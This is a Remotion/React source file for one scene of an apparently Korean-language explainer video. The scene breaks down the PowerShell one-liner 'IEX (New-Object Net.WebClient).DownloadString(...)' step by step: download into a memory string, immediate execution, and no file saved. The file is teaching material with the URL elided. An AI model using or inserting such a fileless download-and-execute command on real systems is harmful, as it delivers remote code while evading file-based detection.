import { Sequence } from "remotion";
import {
  Card,
  colors,
  mono,
  Pill,
  Pop,
  Scene,
  Stage,
  Stamp,
  Text,
} from "../../../shared";
import { ArrowDown, Box, Caps, Column, Show, Slot, useClock } from "../parts";

// 설계도 S13~S15. 같은 명령 카드를 계속 두고 강조만 옮긴다:
// 뒤쪽 DownloadString(자막 1~4) → 앞쪽 IEX(5~6) → 둘 다(7~9).
export const S13Command: React.FC = () => {
  const c = useClock("S13");
  const T = c.T;
  const phase = c.now < T[1] ? 0 : c.now < T[5] ? 1 : c.now < T[7] ? 2 : 3;
  const tone = (on: boolean) =>
    phase === 0 ? colors.text : on ? colors.highlight : colors.textDim;
  return (
    <Scene>
      <Stage>
        <Column gap={22}>
          <Text variant="overline" color={colors.textMuted}>
            이 명령어는 두 부분
          </Text>
          <Card
            width={900}
            style={{ padding: "28px 30px", alignItems: "flex-start" }}
          >
            <div
              style={{
                fontFamily: mono,
                fontSize: 30,
                lineHeight: 1.5,
                textAlign: "left",
                wordBreak: "break-all",
              }}
            >
              <span style={{ color: tone(phase >= 2), fontWeight: 600 }}>
                IEX
              </span>{" "}
              <span style={{ color: tone(phase === 1 || phase === 3) }}>
                (New-Object Net.WebClient).DownloadString(&apos;…/test.ps1&apos;)
              </span>
            </div>
          </Card>
          <Show p={c.ramp(T[5])} dy={0}>
            <Text variant="small" mono color={colors.textMuted}>
              IEX = Invoke-Expression
            </Text>
          </Show>

          <ArrowDown show={c.ramp(T[3])} />
          <Box
            tone="brand"
            show={c.ramp(T[3])}
            sub={'"function Invoke-MemTest { … }"'}
            subMono
          >
            메모리 속 문자열
          </Box>
          <ArrowDown show={c.ramp(T[6])} />
          <Box tone="ok" show={c.ramp(T[6])}>
            코드로 즉시 실행
          </Box>

          <Slot h={80}>
            <Sequence from={c.f(T[8])} layout="none" name="Download pill">
              <Pop name="Download pill">
                <Pill tone="brand">다운로드</Pill>
              </Pop>
            </Sequence>
            <Sequence from={c.f(c.mix(8, 0.5))} layout="none" name="Run pill">
              <Pop name="Run pill">
                <Pill tone="success">실행</Pill>
              </Pop>
            </Sequence>
          </Slot>
          <Slot h={90}>
            <Sequence from={c.f(T[9])} layout="none" name="Stamp">
              <Stamp tone="brand" fontSize={48}>
                파일 저장 없이 한 줄
              </Stamp>
            </Sequence>
          </Slot>
        </Column>
      </Stage>

      <Caps scene="S13" />
    </Scene>
  );
};
